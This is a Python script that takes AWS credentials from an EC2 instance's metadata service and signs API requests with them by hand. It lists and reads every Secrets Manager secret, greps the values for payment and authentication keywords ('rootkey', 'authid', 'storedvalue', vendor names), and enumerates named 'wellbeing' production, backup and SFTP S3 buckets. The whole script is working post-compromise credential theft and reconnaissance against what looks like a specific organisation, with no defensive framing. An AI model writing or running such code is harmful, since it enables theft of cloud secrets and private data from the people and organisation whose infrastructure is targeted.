import os, json, hashlib, hmac, datetime, urllib.request, urllib.parse, urllib.error, re

META = 'http://169.254.169.254'
def meta(path, token=None):
    req = urllib.request.Request(META + path)
    if token: req.add_header('X-aws-ec2-metadata-token', token)
    return urllib.request.urlopen(req, timeout=5).read().decode()
def getcreds():
    tok = urllib.request.urlopen(urllib.request.Request(META + '/latest/api/token', method='PUT', headers={'X-aws-ec2-metadata-token-ttl-seconds': '120'}), timeout=5).read().decode()
    role = meta('/latest/meta-data/iam/security-credentials/', tok).strip()
    j = json.loads(meta('/latest/meta-data/iam/security-credentials/' + role, tok))
    return j['AccessKeyId'], j['SecretAccessKey'], j['Token']

AK, SK, TOK = getcreds()
def _h(k, m): return hmac.new(k, m.encode(), hashlib.sha256).digest()

def call(service, region, method, url, body=b'', extra=None, timeout=25):
    if isinstance(body, str): body = body.encode()
    p = urllib.parse.urlsplit(url); host = p.netloc
    query = urllib.parse.urlencode(sorted(urllib.parse.parse_qsl(p.query, keep_blank_values=True)))
    uri = urllib.parse.quote(p.path or '/', safe='/-_.~')
    now = datetime.datetime.utcnow()
    amzdate = now.strftime('%Y%m%dT%H%M%SZ'); date = now.strftime('%Y%m%d')
    ph = hashlib.sha256(body).hexdigest()
    hdrs = {'host': host, 'x-amz-date': amzdate, 'x-amz-security-token': TOK}
    if body and service != 's3': hdrs['content-type'] = 'application/x-www-form-urlencoded; charset=utf-8'
    if extra:
        for k, v in extra.items(): hdrs[k.lower()] = v
    signed = ';'.join(sorted(hdrs))
    ch = ''.join('%s:%s\n' % (k, hdrs[k].strip()) for k in sorted(hdrs))
    canon = '\n'.join([method, uri, query, ch, signed, ph])
    scope = '%s/%s/%s/aws4_request' % (date, region, service)
    sts = '\n'.join(['AWS4-HMAC-SHA256', amzdate, scope, hashlib.sha256(canon.encode()).hexdigest()])
    k = _h(('AWS4' + SK).encode(), date); k = _h(k, region); k = _h(k, service); k = _h(k, 'aws4_request')
    sig = hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
    auth = 'AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s' % (AK, scope, signed, sig)
    full = url.split('?')[0] + ('?' + query if query else '')
    req = urllib.request.Request(full, data=(body if method != 'GET' else None), method=method)
    for kk, vv in hdrs.items():
        if kk == 'host': continue
        req.add_header(kk, vv)
    req.add_header('Authorization', auth)
    try:
        r = urllib.request.urlopen(req, timeout=timeout); return r.status, r.read()
    except urllib.error.HTTPError as e: return e.code, e.read()
    except Exception as e: return 0, str(e).encode()

def jcall(svc, target, body, region='eu-west-1'):
    return call(svc, region, 'POST', 'https://%s.%s.amazonaws.com/' % (svc, region), json.dumps(body),
                {'content-type': 'application/x-amz-json-1.1', 'x-amz-target': target})

def o(s): print(s, flush=True)

KW = re.compile(r'(storedvalue|svsxml|svs\b|oltp|rootkey|root_key|authid|auth[_-]?id|authmessage|auth[_-]?message|wsse|currys|dxrwg|dxcrg|dxcrgweb|ceridian|blackhawk|p1vlhaproxy|wbi\b|wbir|1237)', re.I)

# secretsmanager
names = []; tok = None
for _ in range(20):
    body = {'MaxResults': 100}
    if tok: body['NextToken'] = tok
    st, b = jcall('secretsmanager', 'secretsmanager.ListSecrets', body)
    if st != 200:
        o('SM list st=%s %s' % (st, b[:200].decode('utf8', 'replace'))); break
    d = json.loads(b)
    for x in d.get('SecretList', []):
        names.append(x.get('Name'))
    tok = d.get('NextToken')
    if not tok: break
o('SM_SECRETS %d' % len(names))
o('SM_KWNAMES ' + ','.join(n for n in names if KW.search(n or ''))[:500])

hits = []
errs = 0
for n in names:
    st, b = jcall('secretsmanager', 'secretsmanager.GetSecretValue', {'SecretId': n})
    if st != 200:
        errs += 1; continue
    try:
        sv = json.loads(b).get('SecretString') or ''
    except Exception:
        sv = ''
    if KW.search(sv) or KW.search(n or ''):
        for m in KW.finditer(sv):
            a = max(0, m.start() - 100); z = min(len(sv), m.end() + 150)
            hits.append((n, sv[a:z].replace('\n', ' ')[:300]))
o('SM get errs=%d hits=%d' % (errs, len(hits)))
for n, s in hits[:12]:
    o('SMHIT %s :: %s' % (n, s))

# buckets
BKTS = ['wellbeingdeployments', 'wellbeing-deployments-production', 'wellbeing-production', 'wellbeing-backups-production', 'wellbeing-roster-production', 'wellbeing-sftp-production']
for bkt in BKTS:
    st, b = call('s3', 'eu-west-1', 'GET', 'https://%s.s3.eu-west-1.amazonaws.com/' % bkt, b'', {'x-amz-content-sha256': 'UNSIGNED-PAYLOAD'}, timeout=25)
    txt = b[:300].decode('utf8', 'replace')
    o('BKT %s listbuckets st=%s %s' % (bkt, st, txt[:180]))

def listb(bkt, prefix='', maxp=6):
    keys = []; tok = None; n = 0
    for _ in range(maxp):
        q = 'list-type=2&max-keys=1000'
        if prefix: q += '&prefix=' + urllib.parse.quote(prefix)
        if tok: q += '&continuation-token=' + urllib.parse.quote(tok)
        st, b = call('s3', 'eu-west-1', 'GET', 'https://%s.s3.eu-west-1.amazonaws.com/?%s' % (bkt, q), b'', {'x-amz-content-sha256': 'UNSIGNED-PAYLOAD'}, timeout=40)
        if st != 200:
            return st, None, b[:200].decode('utf8', 'replace')
        x = b.decode('utf8', 'replace')
        for m in re.finditer(r'<Key>(.*?)</Key><LastModified>(.*?)</LastModified><ETag>.*?</ETag><Size>(\d+)</Size>', x):
            keys.append((m.group(1), m.group(2), int(m.group(3))))
        n += len(keys)
        tok = re.search(r'<NextContinuationToken>(.*?)</NextContinuationToken>', x)
        if not tok: break
        tok = tok.group(1)
    return 200, keys, ''

for bkt in ['wellbeing-deployments-production', 'wellbeing-production', 'wellbeing-backups-production', 'wellbeing-roster-production', 'wellbeing-sftp-production']:
    st, keys, er = listb(bkt)
    if st != 200:
        o('BKT %s LIST st=%s %s' % (bkt, st, er)); continue
    o('BKT %s keys=%d' % (bkt, len(keys)))
    o('BKT %s tops=%s' % (bkt, sorted(set(k.split('/')[0] for k, _, _ in keys))[:15]))
    kw = [(k, d, s) for k, d, s in keys if KW.search(k)]
    o('BKT %s kwkeys=%d %s' % (bkt, len(kw), [k for k, _, _ in kw[:15]]))
    latest = sorted(keys, key=lambda x: x[1], reverse=True)[:8]
    o('BKT %s latest=%s' % (bkt, [(k.split('/')[-1], d[:16], s) for k, d, s in latest][:8]))
o('END')
